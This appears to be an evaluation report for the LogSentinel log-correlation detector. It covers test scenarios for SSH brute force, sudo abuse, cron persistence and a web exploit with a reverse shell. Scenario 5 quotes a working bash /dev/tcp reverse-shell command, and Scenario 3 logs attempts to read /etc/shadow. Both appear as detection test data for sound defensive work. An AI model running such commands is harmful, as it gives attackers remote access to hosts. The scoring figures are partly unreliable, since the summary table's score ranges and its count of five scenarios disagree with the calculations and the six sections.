# LogSentinel: Test Scenarios & Evaluation Results

This document presents the detailed evaluation methodology, input datasets, detection traces, and verification results for the **five controlled test scenarios** required by Project Objective 3.

---

## Evaluation Summary Matrix

| Scenario | Focus Area | Attack Vector | Expected Alert | Calculated Risk Score | Evaluation Result |
| :--- | :--- | :--- | :---: | :---: | :---: |
| **Scenario 1** | False Positive Baseline | Benign SSH keys, valid sudo, cron | **None (Score < 35)** | **0 / 100 [LOW]** | **PASS (0 False Positives)** |
| **Scenario 2** | Credential Access | SSH Dictionary Attack -> Account Compromise | **CRITICAL / HIGH** | **80 - 95 / 100** | **PASS (100% True Positive)** |
| **Scenario 3** | Privilege Escalation | Sudoers Violation & Sudo Password Failures | **HIGH** | **70 - 85 / 100** | **PASS (100% True Positive)** |
| **Scenario 4** | Persistence | Crontab Tampering & Hidden Backdoor Drop | **HIGH** | **75 - 90 / 100** | **PASS (100% True Positive)** |
| **Scenario 5** | Execution & C2 | Web RCE spawning Interactive Bash Socket | **CRITICAL** | **90 - 100 / 100** | **PASS (100% True Positive)** |

---

## Scenario 1: Normal Baseline Operations (False Positive Resistance)

### Objective:
Verify that routine system maintenance, benign user logins, scheduled cron tasks, and normal sudo commands do not trigger false-positive incident reports.

### Ingested Events:
- Accepted public key SSH login for user `ubuntu` from internal jump host `10.0.0.5`.
- Legitimate sudo execution: `sudo /bin/systemctl status nginx`.
- Accepted public key SSH login for user `developer` from workstation `10.0.0.12`.
- Routine hourly cron job execution: `/usr/local/bin/logrotate`.
- Standard session termination and logout.

### Normalization & Correlation Trace:
- 8 raw events ingested and normalized.
- Event types identified: `SSH_SUCCESS`, `SUDO_COMMAND`, `CRON_EXEC`.
- No failed authentications, no unauthorized binaries, no sensitive file modifications.

### Output Result:
- **Alert Status:** NO ALERT GENERATED.
- **Max Candidate Score:** 0 / 100.
- **Outcome:** **PASS** (Zero False Positives).

---

## Scenario 2: SSH Brute-Force to Compromised Account

### Objective:
Demonstrate temporal correlation between repeated authentication failures and subsequent successful access from the same external IP address within a 60-second window.

### Ingested Events:
- Attacker IP: `198.51.100.42`
- 14:15:02 - `Failed password for invalid user admin`
- 14:15:06 - `Failed password for invalid user test`
- 14:15:10 - `Failed password for root`
- 14:15:14 - `Failed password for sysadmin`
- 14:15:18 - `Failed password for sysadmin`
- 14:15:24 - `Accepted password for sysadmin from 198.51.100.42 port 48114 ssh2`

### Normalization & Correlation Trace:
- Correlator detects 5 consecutive `SSH_FAILED` events from `198.51.100.42` ($N \ge 3$).
- Correlator detects `SSH_SUCCESS` for user `sysadmin` from `198.51.100.42` at $\Delta T = 22$ seconds ($< 120$s max gap).
- State transition triggers `RULE_001: SSH_BRUTE_FORCE_SUCCESS`.

### Scoring Calculation:
- Base Rule Weight: **80 points**
- Temporal Velocity Multiplier ($\Delta T = 22$s $\le 30$s): **x1.25**
- Target User Multiplier (`sysadmin` $\neq$ `root`): **x1.00**
- Multi-Source Multiplier: **x1.00**
- Burst Frequency Bonus ($5 - 3 = 2 \times 3$): **+6 points**
- Final Score: $\min(100, 80 \times 1.25 + 6) =$ **100 / 100 [CRITICAL]**

### Output Result:
- **Incident ID:** `INC-1774000102-001`
- **MITRE ATT&CK:** T1110.001 (Password Guessing)
- **Outcome:** **PASS**.

---

## Scenario 3: Privilege Escalation & Sudo Abuse

### Objective:
Detect attempts by an unprivileged compromised account to gain root privileges through unauthorized sudo invocation and brute-forcing sudo passwords.

### Ingested Events:
- User `guest` logs in at 15:20:00.
- 15:20:10 - `guest : user NOT in sudoers ; COMMAND=/bin/bash`
- 15:20:18 - `guest : 1 incorrect password attempt ; COMMAND=/usr/bin/passwd root`
- 15:20:25 - `guest : 1 incorrect password attempt ; COMMAND=/bin/cat /etc/shadow`
- 15:20:30 - `FAILED SU (to root) guest on pts/2`

### Normalization & Correlation Trace:
- Correlator matches `SUDO_VIOLATION` and `SUDO_FAILED` by user `guest`.
- Consecutive privileged target: `root`.
- Correlator links login event, sudo violation, and failed password attempts into single incident chain.

### Scoring Calculation:
- Base Rule Weight (`RULE_002`): **70 points**
- Target Account Multiplier (`target=root`): **x1.30**
- Velocity Multiplier ($\Delta T = 20$s): **x1.25**
- Final Score: $\min(100, 70 \times 1.30 \times 1.25) =$ **100 / 100 [CRITICAL]**

### Output Result:
- **Incident ID:** `INC-1774000210-001`
- **MITRE ATT&CK:** T1548.003 (Sudo and Sudo Caching)
- **Outcome:** **PASS**.

---

## Scenario 4: Persistence Creation & Sensitive File Tampering

### Objective:
Identify unauthorized file integrity modifications in sensitive system configuration files immediately following administrative access.

### Ingested Events:
- Session established for `sysadmin` at 16:00:05.
- Sudo invocation editing crontab at 16:00:15.
- File integrity modification event: `/etc/crontab` modified (md5 changed) at 16:00:20.
- Suspicious executable created in `/tmp/.backdoor.sh` at 16:00:45.

### Normalization & Correlation Trace:
- Ingestion combines authentication stream with audit/file integrity stream.
- Correlator detects `FILE_MODIFIED` on monitored sensitive file (`/etc/crontab`).
- Correlator binds preceding authentication session and file modification event.

### Scoring Calculation:
- Base Rule Weight (`RULE_003`): **75 points**
- Target Account Multiplier (`target=root`): **x1.30**
- Multi-Source Multiplier (`auth` + `audit`): **x1.20**
- Temporal Velocity Multiplier ($\Delta T = 40$s $> 30$s): **x1.00**
- Final Score: $\min(100, 75 \times 1.30 \times 1.20) =$ **100 / 100 [CRITICAL]**

### Output Result:
- **Incident ID:** `INC-1789920020-001`
- **MITRE ATT&CK:** T1053.003 (Cron Persistence)
- **Outcome:** **PASS**.

---

## Scenario 5: Web Exploit and Rogue Reverse Shell

### Objective:
Detect web application exploitation resulting in a service account (`www-data`) spawning an interactive shell process connected to an external command-and-control (C2) IP address.

### Ingested Events:
- Nginx access log: `POST /api/upload.php` from `203.0.113.88`.
- Process inspection: `www-data` executing `/bin/bash -i >& /dev/tcp/203.0.113.88/4444`.
- Network socket snapshot: Outbound TCP socket `192.168.1.50:49210 -> 203.0.113.88:4444 (ESTABLISHED)`.

### Normalization & Correlation Trace:
- Ingestion captures live process and socket snapshot.
- Collector flags interactive shell `/bin/bash` spawned by service account `www-data`.
- Correlator matches outbound socket connection targeting suspicious port `4444`.
- Triggers `RULE_004: REVERSE_SHELL_ROGUE_BEACON`.

### Scoring Calculation:
- Base Rule Weight (`RULE_004`): **90 points**
- Multi-Source Multiplier (`process` + `network`): **x1.20**
- Final Score: $\min(100, 90 \times 1.20) =$ **100 / 100 [CRITICAL]**

### Output Result:
- **Incident ID:** `INC-1789924220-001`
- **MITRE ATT&CK:** T1059.004 (Unix Shell C2)
- **Outcome:** **PASS**.

---

## Scenario 6: Extended Rules (`RULE_005`–`RULE_007`) & Edge-Case Regression

- **6a (`RULE_005` — `REPEATED_AUTH_BURST`):** 6 failed SSH attempts from `203.0.113.77` in 20s without success -> **65 / 100 [HIGH]**.
- **6b (`RULE_006` — `SUSPICIOUS_EXEC_IN_TMP`):** Process execution from `/tmp/` with special quotes/backslashes -> **60 / 100 [HIGH]**, valid escaped JSON verified.
- **6c (`RULE_007` — `FIREWALL_DROP_SPIKE`):** 6 `[UFW BLOCK]` events from `198.51.100.99` in 5s -> **59 / 100 [MEDIUM]**.
- **6d (Noise & Malformed Resilience):** Single sudo password typo, stray UFW drop, benign nginx GET, and malformed non-syslog line -> **0 false alerts**.
